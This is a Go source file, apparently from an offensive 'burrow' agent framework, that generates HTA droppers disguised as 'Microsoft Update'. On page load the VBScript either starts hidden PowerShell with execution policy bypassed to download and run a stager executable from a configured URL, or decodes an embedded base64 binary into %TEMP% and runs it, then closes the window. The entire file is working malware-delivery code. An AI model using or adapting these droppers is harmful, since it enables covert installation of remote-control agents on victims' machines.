package payload

import (
	"fmt"
	"strings"
)

func generateHTA(cfg Config) ([]byte, error) {
	if cfg.Embed != "" {
		return generateHTAEmbedded(cfg)
	}
	return generateHTADownload(cfg)
}

func generateHTADownload(cfg Config) ([]byte, error) {
	args := buildAgentArgs(cfg)
	dl := downloadURL(cfg)
	template := `<html>
<head><title>Microsoft Update</title></head>
<script language="VBScript">
Sub Window_OnLoad
  Dim objShell, cmd, tmp, exe
  Set objShell = CreateObject("WScript.Shell")
  tmp = objShell.ExpandEnvironmentStrings("%%TEMP%%")
  exe = tmp & "\burrow_stager.exe"
  cmd = "powershell -ExecutionPolicy Bypass -NoProfile -NonInteractive -WindowStyle Hidden -Command ""[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;(New-Object Net.WebClient).DownloadFile('DL_URL',exe_file);Start-Process exe_file -ArgumentList '-c','AGENT_ARGS' -WindowStyle Hidden"""
  cmd = Replace(cmd, "DL_URL", "%s")
  cmd = Replace(cmd, "exe_file", exe)
  cmd = Replace(cmd, "AGENT_ARGS", "%s")
  objShell.Run cmd, 0, False
  Window.Close
End Sub
</script>
<body onload="Window_OnLoad"></body>
</html>
`
	return []byte(fmt.Sprintf(template, dl, args)), nil
}

func generateHTAEmbedded(cfg Config) ([]byte, error) {
	b64, err := loadEmbeddedBinary(cfg.Embed)
	if err != nil {
		return nil, err
	}
	args := buildAgentArgs(cfg)
	template := `<html>
<head><title>Microsoft Update</title></head>
<script language="VBScript">
Sub Window_OnLoad
  Dim objShell, objStream, tmp, exe
  Set objShell = CreateObject("WScript.Shell")
  tmp = objShell.ExpandEnvironmentStrings("%%TEMP%%")
  exe = tmp & "\burrow_stager.exe"
  Set objStream = CreateObject("ADODB.Stream")
  objStream.Open
  objStream.Type = 1
  objStream.Write DecodeBase64(Replace("B64_PLACEHOLDER", vbCrLf, ""))
  objStream.SaveToFile exe, 2
  objStream.Close
  objShell.Run """" & exe & """ -c AGENT_ARGS_EMBED", 0, False
  Window.Close
End Sub

Function DecodeBase64(s)
  Dim objXML, objNode
  Set objXML = CreateObject("MSXML2.DOMDocument")
  Set objNode = objXML.createElement("b64")
  objNode.DataType = "bin.base64"
  objNode.Text = s
  DecodeBase64 = objNode.NodeTypedValue
End Function
</script>
<body onload="Window_OnLoad"></body>
</html>
`
	out := strings.ReplaceAll(template, "B64_PLACEHOLDER", b64)
	out = strings.ReplaceAll(out, "AGENT_ARGS_EMBED", args)
	return []byte(out), nil
}